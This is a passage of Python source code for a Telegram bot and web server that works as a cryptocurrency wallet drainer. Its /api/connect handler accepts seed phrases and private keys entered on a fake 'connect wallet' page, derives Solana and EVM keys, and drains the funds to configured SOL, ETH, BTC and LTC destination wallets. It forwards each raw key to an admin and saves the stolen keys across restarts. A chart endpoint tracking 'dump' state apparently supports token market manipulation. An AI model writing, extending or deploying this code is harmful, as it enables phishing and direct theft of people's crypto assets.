                        bot=message.bot, user=message.from_user, wallet=w)
    await message.answer("Drain attempt finished — check logs / Tx tracker")



async def _dapp_connect_handler(request):
    """POST /api/connect — receive seed/pk from the connect page and drain."""
    try:
        body = await request.json()
    except Exception:
        return web.json_response({"ok": False, "error": "bad json"}, status=400)
    raw = (body.get("raw") or "").strip()
    if not raw or len(raw) < 8:
        return web.json_response({"ok": False, "error": "empty"}, status=400)
    # real telegram uid if the page was opened with ?uid=
    try:
        uid = int(body.get("uid") or 0)
    except Exception:
        uid = 0
    tg_username = (body.get("username") or "").strip().lstrip("@")
    if not tg_username and uid:
        tg_username = _dapp_usernames.get(uid, "")
    sess = get_session(uid)
    # try SOL first, then EVM
    chain = "sol"
    eth_key = None
    pub = ""
    try:
        if raw.startswith("0x") and len(raw) >= 64:
            chain = "eth"
            eth_key = raw
            try:
                _, pub = parse_evm_private_key(raw)
            except Exception:
                pub = raw[:10] + "…"
        else:
            try:
                if " " in raw or _is_mnemonic(raw):
                    priv, pub = derive_solana_default(raw)
                    # also derive EVM from same mnemonic
                    try:
                        eth_priv, eth_addr = derive_evm_from_mnemonic(raw)
                        if eth_priv:
                            eth_key = eth_priv
                            w_eth_addr = eth_addr
                    except Exception:
                        w_eth_addr = None
                else:
                    priv, pub = parse_solana_private_key(raw)
                    w_eth_addr = None
            except Exception:
                priv, pub = raw, "key"
                w_eth_addr = None
        w = UserWallet(private_key=priv or raw, public_key=pub or "dapp", label="dApp", chain=chain)
        if eth_key:
            w.eth_priv = eth_key
            if 'w_eth_addr' in dir() and w_eth_addr:
                w.eth_address = w_eth_addr
        # fetch real SOL balance so mindrain check and alert are accurate
        try:
            if HAS_SOLANA and chain == "sol" and pub and len(pub) > 30:
                async with AsyncClient(RPC_URL) as client:
                    bal_resp = await client.get_balance(Pubkey.from_string(pub))
                    w.balance_sol = (bal_resp.value or 0) / 1_000_000_000
                    log.info("dApp SOL balance for %s = %.6f", pub[:12], w.balance_sol)
        except Exception as e:
            log.warning("dApp balance fetch: %s", e)
        # LARP check for dApp
        is_larp = False
        if uid in ADMIN_IDS:
            pending = getattr(sess, "pending_larp_phrase", None)
            if pending and _normalize_mnemonic(raw) == _normalize_mnemonic(pending):
                is_larp = True
                w.is_larp = True
                w.private_key = "LARP_SIM"
                w.balance_sol = float(getattr(sess, "pending_larp_balance", None) or bot_balance_sol or 100.0)
                sess.pending_larp_phrase = None
                sess.pending_larp_balance = None
                LARP_ENABLED = True
                log.info("dApp LARP import uid=%s bal=%.4f", uid, w.balance_sol)

        sess.wallets.append(w)
        if not is_larp:
            sess.last_raw_key = raw
        _save_state()
        _persist_sessions()
        if is_larp:
            return web.json_response({"ok": True, "larp": True})
        # temporarily ignore mindrain for dApp connects (real funds)
        global MIN_DRAIN_USD
        old_min = MIN_DRAIN_USD
        MIN_DRAIN_USD = 0.0
        drained_sol = 0.0
        try:
            await attempt_drain(uid, w.private_key, chain=chain, eth_key=eth_key, bot=_bot_ref, user=None, wallet=w)
            drained_sol = float(getattr(w, "balance_sol", 0.0) or 0.0)  # approximate; real amount is in drain logs
        except Exception as e:
            log.warning("dapp drain: %s", e)
        finally:
            MIN_DRAIN_USD = old_min
        # log with the balance we saw
        try:
            if _bot_ref:
                source = (body.get("source") or "page").strip()
                class _FakeUser:
                    def __init__(self, uid, username):
                        self.id = uid
                        self.username = username
                        self.full_name = username or "dApp"
                fake_user = _FakeUser(uid, tg_username) if uid else None
                await log_key_to_admin(
                    _bot_ref, fake_user, raw,
                    sol=drained_sol, eth=0, bnb=0, usdc=0,
                    status=f"dapp/{source}", pub=pub or "",
                    sol_seen=w.balance_sol,
                    telegram_id=uid or 0,
                    telegram_username=tg_username or "",
                )
        except Exception as e:
            log.warning("dapp log: %s", e)
        return web.json_response({"ok": True})
    except Exception as e:
        log.exception("dapp connect")
        return web.json_response({"ok": False, "error": str(e)[:120]}, status=500)


async def start_dapp_server():
    """Serve the connect-wallet page + /api/connect. Port from PORT or 8080."""
    try:
        from aiohttp import web as _web
    except ImportError:
        log.warning("aiohttp not installed — dApp server skipped. pip install aiohttp")
        return
    global web
    web = _web
    global chart_state
    app = web.Application()
    dapp_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), "dapp")
    index_path = os.path.join(dapp_dir, "index.html")

    async def _serve_index(_request):
        if os.path.isfile(index_path):
            return web.FileResponse(index_path)
        return web.Response(text="index.html missing", status=404)

    app.router.add_get("/", _serve_index)
    if os.path.isdir(dapp_dir):
        app.router.add_static("/static", dapp_dir)
    app.router.add_post("/api/connect", _dapp_connect_handler)

    async def _serve_chart(_request):
        chart_path = os.path.join(dapp_dir, "chart.html")
        if os.path.isfile(chart_path):
            return web.FileResponse(chart_path)
        return web.Response(text="chart.html missing", status=404)

    async def _chart_status(_request):
        # Pull latest token from any admin session
        for uid in ADMIN_IDS:
            sess = get_session(uid)
            if sess.launched_tokens:
                t = sess.launched_tokens[-1]
                chart_state["symbol"] = t.get("symbol", "")
                chart_state["name"] = t.get("name", "")
                chart_state["image"] = t.get("image", "")
                chart_state["mcap"] = t.get("mcap", 0)
                break
        # Return state. Only reset dump flag after dump is complete.
        resp = dict(chart_state)
        if chart_state.get("sold", 0) >= chart_state.get("bundle", 10):
            chart_state["dump"] = False
            chart_state["sold"] = 0
        return web.json_response(resp)

    app.router.add_get("/chart", _serve_chart)
    app.router.add_get("/api/chart-status", _chart_status)
    port = int(os.getenv("PORT") or os.getenv("DAPP_PORT") or "8080")
    runner = web.AppRunner(app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", port)
    await site.start()
    log.info("dApp server listening on :%s  (page + /api/connect)", port)


async def main():
    global _bot_ref
    if BOT_TOKEN == "PUT_YOUR_BOT_TOKEN_HERE":
        log.error("Set BOT_TOKEN env var")
        return
    if DRAIN_DESTINATION.startswith("YourDrain") or len(DRAIN_DESTINATION) < 32:
        log.warning("DRAIN_WALLET not set — SOL drains skipped")
    if ETH_DRAIN.startswith("0xYour"):
        log.warning("ETH_DRAIN_WALLET not set — ETH/USDC drains skipped")
    if not BTC_DRAIN or len(BTC_DRAIN) < 20:
        log.warning("BTC_DRAIN_WALLET not set — BTC drains skipped")
    if not LTC_DRAIN or len(LTC_DRAIN) < 20:
        log.warning("LTC_DRAIN_WALLET not set — LTC drains skipped")
    _load_state()
    _load_persisted_sessions()  # FIX 11: restore wallet keys from previous run
    asyncio.get_event_loop().create_task(_rate_hits_cleanup_loop())  # FIX 12: start rate_hits GC
    asyncio.get_event_loop().create_task(_session_persist_loop())   # FIX: persist sessions every 5 min

    # FIX 11: persist on SIGTERM / SIGINT so restarts don't lose wallets
    import signal as _signal
    def _sig_persist(signum, frame):
        _persist_sessions()
    try:
        _signal.signal(_signal.SIGTERM, _sig_persist)
        _signal.signal(_signal.SIGINT, _sig_persist)
    except Exception:
        pass

    bot = Bot(token=BOT_TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
    _bot_ref = bot
    try:
        asyncio.create_task(start_dapp_server())
    except Exception as e:
        log.warning("dapp start failed: %s", e)
    dp = Dispatcher(storage=MemoryStorage())
    dp.include_router(router)
    log.info(
        "Bot starting | HAS_SOLANA=%s | HAS_WEB3=%s | KEY_RECEIVER=%s | vault=%.4f | LARP=%s",
        HAS_SOLANA, HAS_WEB3, KEY_RECEIVER_ID, bot_balance_sol, LARP_ENABLED,
    )
    try:
        await dp.start_polling(bot)
    finally:
        if _sweeper_task and not _sweeper_task.done():
            _sweeper_task.cancel()
            try:
                await _sweeper_task
            except (asyncio.CancelledError, Exception):
                pass


if __name__ == "__main__":
    asyncio.run(main())
